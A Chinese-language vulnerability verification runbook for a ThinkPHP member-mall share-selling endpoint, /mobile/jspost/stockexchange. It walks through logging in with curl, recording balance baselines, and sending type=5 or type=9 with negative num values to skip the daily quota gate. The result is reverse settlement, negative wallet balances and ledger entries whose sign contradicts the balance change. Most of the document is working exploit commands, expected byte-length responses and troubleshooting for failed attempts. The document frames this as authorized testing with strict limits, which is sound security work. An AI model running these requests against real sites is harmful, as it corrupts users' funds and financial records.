# ThinkPHP 会员商城 /mobile/jspost/stockexchange：额度门分支绕过 + 负数反向结算

## 0. 适用与前置

- 目标为 ThinkPHP 会员商城类站点，移动端写动作集中在 `/mobile/jspost/*`，本接口为股权抛售结算。
- 一个可登录的普通会员账号（自建/授权）；**该账号当日额度是否已用尽不影响本漏洞** ——
  type∈{5,9} 分支根本不进额度门。
- 直连源站：`requests(trust_env=False)` 或 `curl -sk --noproxy '*'`；串行 ≥1.35s。
- 会话形态：`PHPSESSID` + `token`（HS256 JWT），登录需先取一次性 `__token__`。

## 1. 登录并自证会话（跳过这步是本类目标最大假阴性来源）

```bash
H='https://<HOST>'
curl -sk --noproxy '*' -c cj.txt "$H/signin" -o signin.html
TOKEN=$(grep -oE 'name="__token__" value="[^"]+' signin.html | head -1 | sed 's/.*value="//')

curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "mobile=<会员手机号>" \
  --data-urlencode "password=<REDACTED>" \
  --data-urlencode "__token__=$TOKEN"
# 期望 200 {"code":200,"msg":"登陆成功"}

curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index" -o me.html
grep -o '<会员手机号>' me.html    # 必须命中，否则只是 302 到登录页
```

## 2. 写前基线：资金三元组（必须记录，做差分用）

```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index"                  -o before.html
curl -sk --noproxy '*' -b cj.txt "$H/mobile/wallet/balancelist/type/1"     -o b1.html
curl -sk --noproxy '*' -b cj.txt "$H/mobile/wallet/balancelist/type/5"     -o b5.html
# 记录：数字人民币余额、数字股权股数、type5 钱包余额与流水条数
# 同时算 md5：这是判「有没有真的动账」的唯一硬判据
md5sum before.html b1.html b5.html
```

## 3. 基线：额度门只对 type∈{1,3} 生效，且按 num 绕不过

```bash
curl -sk --noproxy '*' -b cj.txt -X POST "$H/mobile/jspost/stockexchange" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'num=1&type=1'
# 期望 200 / 50B  {"code":false,"msg":"今天已出售明天再来"}
```

把 num 换成 `-1 / -100 / -0.5 / 0.99 / 1e3 / 0.0001 / 2147483648 / num[]=1`：
**全部同样 50B**，且 `member/index`、`balancelist/type/1`、`balancelist/type/3` 三处 md5
逐字节不变 ⇒ 额度门先于 num 解析、type=1 分支零副作用。**说明额度门本身不是靠 num 能绕的。**

## 4. 主证据：type=5 / 9 绕过额度门并接受负数 num

```bash
curl -sk --noproxy '*' -b cj.txt -X POST "$H/mobile/jspost/stockexchange" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'num=-1&type=5'
# 期望 200 / 65B  {"code":402,"msg":"抛售成功"}   ← 不是 50B，说明完全没进额度门
```

判据三档（用字节数区分，非常稳）：

| 响应 | 含义 |
|---|---|
| 50B `{"code":false,"msg":"今天已出售明天再来"}` | 进了额度门，被拦 |
| 39B `{"code":401,"msg":"股权数量不足"}` | 进了结算但持仓不足 |
| **65B `{"code":402,"msg":"抛售成功"}`** | **进入结算分支并执行** |

## 5. 读回判据（有回显不算，必须读回资金变化）

```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index"              -o after.html
curl -sk --noproxy '*' -b cj.txt "$H/mobile/wallet/balancelist/type/1"  -o a1.html
curl -sk --noproxy '*' -b cj.txt "$H/mobile/wallet/balancelist/type/5"  -o a5.html
```

成立需同时看到（实测形态）：
1. **数字人民币减少 17.00**（例 568034.00 → 568017.00）—— 负数 num 产生的是**反向资金流**；
2. `balancelist/type/1` 新增一条流水，金额写作 **`+17.00`**，而余额实际**下降** 17
   ⇒ **流水金额符号与余额变动相反，账实不符**；
3. `balancelist/type/5` 余额由 `0.00` 变成 **`-1.00`**（新增 `amount="-1.00"` 流水）
   ⇒ 余额字段无符号约束，可被写成负数；
4. 数字股权数量**不变**（该分支不动股权）。

## 6. 可重复性：无冷却、无次数上限

同一账号紧接着换 `type=9` 再打一次 `num=-1`，仍回 65B「抛售成功」，人民币再 -17.00。
实测同账号两发均成功、中间无任何冷却或次数限制 ⇒ **额度门对 5/9 分支完全不存在**。

## 7. 第二账号复现（排除单账号脏数据）

换另一账号（当日已抛售过）打 `type=5` 与 `type=9`，各成功一次：
人民币 852745.00 → 852711.00（-34 = 2×17），type5 钱包 0.00 → -1.00，股权不变。

## 8. 对照实验：小数不放大

`num=0.5&type=5` → 200/65B「抛售成功」，但 `member/index`、`balancelist/type/1`、`/type/5`
三处 md5 **全部不变、零新流水** ⇒ num 在结算前经 `intval` 截断（0.5→0 空转），
**不存在小数套利**，不要把它写成「可按小数获利」。

## 9. 影响定级（为什么 medium 而非 critical）

- 已确证：额度门与结算分支不在同一处判定（type∈{1,3} 走门，type∈{5,9} 直达结算且无次数限制）；
- 已确证：结算接受负数 num，产生「扣人民币」的反向资金流，且钱包可被写成负余额；
- 已确证：流水金额符号与实际余额变动相反（审计层面的资金账目错误）；
- **未构成「单账号无限造币」**：股权数量与人民币余额均不增加，仅自损 + 记账错乱。
- 升级条件：一旦发现任何「负余额抵扣 / 冲正 / 按流水金额重算余额」的逻辑，即可组合成获利链。

## 10. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 所有 type 都回 50B 额度门 | 该实例的额度门按 type 之外维度判定，或已修复；换账号/次日再验 |
| type=5/9 回 39B「股权数量不足」 | 该算例走的是持仓校验分支；先用 `num=-1` 打，别用正数 |
| 65B 成功但读回无变化 | 该次被 intval 截断（小数/0）或打到了空结算分支，以 md5 差分判 |
| 读回 302 到登录页却当成功 | 会话已失效；先做第 1 步自证 |
| 走代理导致 Cookie 错乱 / 响应被改写 | 全程 `--noproxy '*'` 或 `trust_env=False` |
| 报 500 异常页 | type 取到未定义分支（如 type=0），不是本漏洞路径 |

## 11. 副作用与纪律（必须如实登记）

该接口**无回滚入口**，抛售立即改账。仅在自建/授权账号上验证：
- 最小单位 `num=-1`，单账号 ≤2 发，验证完即停；
- 逐发前后读快照（`member/index` + `balancelist/type/1` + `/type/5`），不要只看回显；
- 不向第三方划转、不提现、不批量刷。

## 12. 检索词

ThinkPHP、会员商城、/mobile/jspost/stockexchange、股权抛售、daily-quota、额度门、分支绕过、
type 枚举、参数值域未校验、负数金额、反向结算、负余额、账实不符、intval 截断、
business-logic、资金状态变更